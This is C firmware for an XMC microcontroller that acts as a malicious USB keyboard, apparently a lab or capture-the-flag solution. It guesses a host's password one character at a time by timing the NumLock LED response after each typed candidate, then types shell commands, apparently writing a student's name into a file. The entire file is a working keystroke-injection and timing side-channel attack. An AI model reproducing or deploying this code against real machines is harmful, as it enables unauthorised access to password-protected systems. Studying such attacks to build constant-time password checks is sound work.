#include <xmc_common.h>
#include <xmc_gpio.h>
#include "KeyboardHID.h"
#include "german_keyboardCodes.h"

#define LED1 P1_1
#define LED2 P1_0

#define WITH_SHIFT 0b00000010
#define WITH_ALTGR 0b01000000

bool characterSent = false;

uint8_t indexToSend = 0;

uint16_t timingCounter = 0;

unsigned char stringToSend[100] = {};
uint8_t sizeToSend = 0;

// const unsigned char PWchars[84] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890!()-_+=~;:,.<>[]{}/?&$"; Enter = 84, Space = 85, CapsLock = 86

const unsigned char PWmodifiers[87] = {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
									   WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT,
									   0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
									   WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, 0, WITH_SHIFT, 0, WITH_SHIFT, WITH_ALTGR, WITH_SHIFT, WITH_SHIFT, 0, 0, 0, WITH_SHIFT, WITH_ALTGR, WITH_ALTGR, WITH_ALTGR, WITH_ALTGR, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT, WITH_SHIFT,
									   0, 0, 0};

const unsigned char PWkeycodes[87] = {GERMAN_KEYBOARD_SC_A, GERMAN_KEYBOARD_SC_B, GERMAN_KEYBOARD_SC_C, GERMAN_KEYBOARD_SC_D, GERMAN_KEYBOARD_SC_E, GERMAN_KEYBOARD_SC_F, GERMAN_KEYBOARD_SC_G, GERMAN_KEYBOARD_SC_H, GERMAN_KEYBOARD_SC_I, GERMAN_KEYBOARD_SC_J, GERMAN_KEYBOARD_SC_K, GERMAN_KEYBOARD_SC_L, GERMAN_KEYBOARD_SC_M, GERMAN_KEYBOARD_SC_N, GERMAN_KEYBOARD_SC_O, GERMAN_KEYBOARD_SC_P, GERMAN_KEYBOARD_SC_Q, GERMAN_KEYBOARD_SC_R, GERMAN_KEYBOARD_SC_S, GERMAN_KEYBOARD_SC_T, GERMAN_KEYBOARD_SC_U, GERMAN_KEYBOARD_SC_V, GERMAN_KEYBOARD_SC_W, GERMAN_KEYBOARD_SC_X, GERMAN_KEYBOARD_SC_Y, GERMAN_KEYBOARD_SC_Z,
									  GERMAN_KEYBOARD_SC_A, GERMAN_KEYBOARD_SC_B, GERMAN_KEYBOARD_SC_C, GERMAN_KEYBOARD_SC_D, GERMAN_KEYBOARD_SC_E, GERMAN_KEYBOARD_SC_F, GERMAN_KEYBOARD_SC_G, GERMAN_KEYBOARD_SC_H, GERMAN_KEYBOARD_SC_I, GERMAN_KEYBOARD_SC_J, GERMAN_KEYBOARD_SC_K, GERMAN_KEYBOARD_SC_L, GERMAN_KEYBOARD_SC_M, GERMAN_KEYBOARD_SC_N, GERMAN_KEYBOARD_SC_O, GERMAN_KEYBOARD_SC_P, GERMAN_KEYBOARD_SC_Q, GERMAN_KEYBOARD_SC_R, GERMAN_KEYBOARD_SC_S, GERMAN_KEYBOARD_SC_T, GERMAN_KEYBOARD_SC_U, GERMAN_KEYBOARD_SC_V, GERMAN_KEYBOARD_SC_W, GERMAN_KEYBOARD_SC_X, GERMAN_KEYBOARD_SC_Y, GERMAN_KEYBOARD_SC_Z,
									  GERMAN_KEYBOARD_SC_1_AND_EXCLAMATION, GERMAN_KEYBOARD_SC_2_AND_QUOTES, GERMAN_KEYBOARD_SC_3_AND_PARAGRAPH, GERMAN_KEYBOARD_SC_4_AND_DOLLAR, GERMAN_KEYBOARD_SC_5_AND_PERCENTAGE, GERMAN_KEYBOARD_SC_6_AND_AMPERSAND, GERMAN_KEYBOARD_SC_7_AND_SLASH_AND_OPENING_BRACE, GERMAN_KEYBOARD_SC_8_AND_OPENING_PARENTHESIS_AND_OPENING_BRACKET, GERMAN_KEYBOARD_SC_9_AND_CLOSING_PARENTHESIS_AND_CLOSING_BRACKET, GERMAN_KEYBOARD_SC_0_AND_EQUAL_AND_CLOSING_BRACE,
									  GERMAN_KEYBOARD_SC_1_AND_EXCLAMATION, GERMAN_KEYBOARD_SC_8_AND_OPENING_PARENTHESIS_AND_OPENING_BRACKET, GERMAN_KEYBOARD_SC_9_AND_CLOSING_PARENTHESIS_AND_CLOSING_BRACKET, GERMAN_KEYBOARD_SC_MINUS_AND_UNDERSCORE, GERMAN_KEYBOARD_SC_MINUS_AND_UNDERSCORE, GERMAN_KEYBOARD_SC_PLUS_AND_ASTERISK_AND_TILDE, GERMAN_KEYBOARD_SC_0_AND_EQUAL_AND_CLOSING_BRACE, GERMAN_KEYBOARD_SC_PLUS_AND_ASTERISK_AND_TILDE, GERMAN_KEYBOARD_SC_COMMA_AND_SEMICOLON, GERMAN_KEYBOARD_SC_DOT_AND_COLON, GERMAN_KEYBOARD_SC_COMMA_AND_SEMICOLON, GERMAN_KEYBOARD_SC_DOT_AND_COLON, GERMAN_KEYBOARD_SC_LESS_THAN_AND_GREATER_THAN_AND_PIPE, GERMAN_KEYBOARD_SC_LESS_THAN_AND_GREATER_THAN_AND_PIPE, GERMAN_KEYBOARD_SC_8_AND_OPENING_PARENTHESIS_AND_OPENING_BRACKET, GERMAN_KEYBOARD_SC_9_AND_CLOSING_PARENTHESIS_AND_CLOSING_BRACKET, GERMAN_KEYBOARD_SC_7_AND_SLASH_AND_OPENING_BRACE, GERMAN_KEYBOARD_SC_0_AND_EQUAL_AND_CLOSING_BRACE, GERMAN_KEYBOARD_SC_7_AND_SLASH_AND_OPENING_BRACE, GERMAN_KEYBOARD_SC_SHARP_S_AND_QUESTION_AND_BACKSLASH, GERMAN_KEYBOARD_SC_6_AND_AMPERSAND, GERMAN_KEYBOARD_SC_4_AND_DOLLAR,
									  GERMAN_KEYBOARD_SC_ENTER, GERMAN_KEYBOARD_SC_SPACE, GERMAN_KEYBOARD_SC_CAPSLOCK};

unsigned char currentPW[25] = {};

bool statusNUM = false;
bool statusCAPS = false;
bool Cracked = false;

XMC_SCU_CLOCK_CONFIG_t clock_config = {
	.syspll_config.p_div = 2,
	.syspll_config.n_div = 80,
	.syspll_config.k_div = 4,
	.syspll_config.mode = XMC_SCU_CLOCK_SYSPLL_MODE_NORMAL,
	.syspll_config.clksrc = XMC_SCU_CLOCK_SYSPLLCLKSRC_OSCHP,
	.enable_oschp = true,
	.calibration_mode = XMC_SCU_CLOCK_FOFI_CALIBRATION_MODE_FACTORY,
	.fsys_clksrc = XMC_SCU_CLOCK_SYSCLKSRC_PLL,
	.fsys_clkdiv = 1,
	.fcpu_clkdiv = 1,
	.fccu_clkdiv = 1,
	.fperipheral_clkdiv = 1};

void SystemCoreClockSetup(void)
{
	/* Setup settings for USB clock */
	XMC_SCU_CLOCK_Init(&clock_config);

	XMC_SCU_CLOCK_EnableUsbPll();
	XMC_SCU_CLOCK_StartUsbPll(2, 64);
	XMC_SCU_CLOCK_SetUsbClockDivider(4);
	XMC_SCU_CLOCK_SetUsbClockSource(XMC_SCU_CLOCK_USBCLKSRC_USBPLL);
	XMC_SCU_CLOCK_EnableClock(XMC_SCU_CLOCK_USB);

	SystemCoreClockUpdate();
}

void SysTick_Handler(void)
{
	timingCounter++;
}

void Timing_Start(void)
{
	timingCounter = 0;
}

uint16_t Timing_Stop(void)
{
	uint16_t ms = timingCounter;
	timingCounter = 0;
	return ms;
}

// Callback function called when a new HID report needs to be created
bool CALLBACK_HID_Device_CreateHIDReport(
	USB_ClassInfo_HID_Device_t *const HIDInterfaceInfo,
	uint8_t *const ReportID,
	const uint8_t ReportType,
	void *ReportData,
	uint16_t *const ReportSize)
{
	USB_KeyboardReport_Data_t *report = (USB_KeyboardReport_Data_t *)ReportData;
	*ReportSize = sizeof(USB_KeyboardReport_Data_t);
	uint8_t characterIndex;
	if (indexToSend < sizeToSend)
	{
		if (characterSent)
		{
			report->Modifier = 0;
			report->Reserved = 0;
			report->KeyCode[0] = 0;
			characterSent = false;
			++indexToSend;
		}
		else
		{
			characterIndex = stringToSend[indexToSend];
			report->Modifier = PWmodifiers[characterIndex];
			report->Reserved = 0;
			report->KeyCode[0] = PWkeycodes[characterIndex];
			characterSent = true;
		}
	}
	return true;
}

// Called on report input. For keyboard HID devices, that's the state of the LEDs
void CALLBACK_HID_Device_ProcessHIDReport(
	USB_ClassInfo_HID_Device_t *const HIDInterfaceInfo,
	const uint8_t ReportID,
	const uint8_t ReportType,
	const void *ReportData,
	const uint16_t ReportSize)
{
	uint8_t *report = (uint8_t *)ReportData;

	if (*report & HID_KEYBOARD_LED_NUMLOCK)
	{
		XMC_GPIO_SetOutputHigh(LED1);
		statusNUM = true;
	}
	else
	{
		XMC_GPIO_SetOutputLow(LED1);
		statusNUM = false;
	}

	if (*report & HID_KEYBOARD_LED_CAPSLOCK)
	{
		XMC_GPIO_SetOutputHigh(LED2);
		statusCAPS = true;
	}
	else
	{
		XMC_GPIO_SetOutputLow(LED2);
		statusCAPS = false;
	}
}

void Copy_Char(unsigned char inputString[], uint8_t size)
{
	memset(stringToSend, 0, 100);
	memcpy(stringToSend, inputString, size);
	sizeToSend = size;
	indexToSend = 0;
}

void Try(uint8_t digit)
{
	uint8_t rightDigit = 0;
	uint16_t execTime = 0, history_execTime = 0;
	for (uint8_t i = 0; i < 83; i++)
	{
		currentPW[digit] = i;
		currentPW[digit + 1] = 84;
		Copy_Char(currentPW, digit + 2);
		while (statusNUM)
		{
			HID_Device_USBTask(&Keyboard_HID_Interface);
		}

		Timing_Start();

		while (!statusNUM)
		{
			HID_Device_USBTask(&Keyboard_HID_Interface);
			if (timingCounter > 1000)
			{
				goto timeout;
			}
		}
		execTime = Timing_Stop();
		if (execTime > history_execTime)
		{
			history_execTime = execTime;
			rightDigit = i;
		}
	}
	currentPW[digit] = rightDigit;
timeout:
	execTime, history_execTime = 0;
	if (statusCAPS)
	{
		Cracked = true;
	}
}

int main(void)
{
	XMC_GPIO_SetMode(LED1, XMC_GPIO_MODE_OUTPUT_PUSH_PULL);
	XMC_GPIO_SetMode(LED2, XMC_GPIO_MODE_OUTPUT_PUSH_PULL);
	USB_Init();
	SysTick_Config(SystemCoreClock / 1000);

	for (uint32_t i = 0; i < 10e6; ++i)
		;

	for (uint8_t i = 0; i < 25; i++)
	{
		if (Cracked)
		{
			break;
		}
		else
		{
			Try(i);
		}
	}

	const unsigned char CapsLock[1] = {86};
	Copy_Char(CapsLock, 1);
	while (statusCAPS)
	{
		HID_Device_USBTask(&Keyboard_HID_Interface);
	}

	const unsigned char cmd1[5] = {2, 3, 85, 69, 84}; //cd ~
	Copy_Char(cmd1, 5);
	for (uint16_t i = 0; i < 50000; ++i)
	{
		HID_Device_USBTask(&Keyboard_HID_Interface);
	}

	const unsigned char cmd2[40] = { 4, 2, 7, 14, 85, 50, 20, 13, 22, 4, 8, 85, 32, 20, 14, 75, 61, 54, 58, 60, 59, 53, 56, 56, 84};
	Copy_Char(cmd2, 40);
	for (uint16_t i = 0; i < 50000; ++i)
	{
		HID_Device_USBTask(&Keyboard_HID_Interface);
	}

	while (true)
	{
		HID_Device_USBTask(&Keyboard_HID_Interface);
	}
}
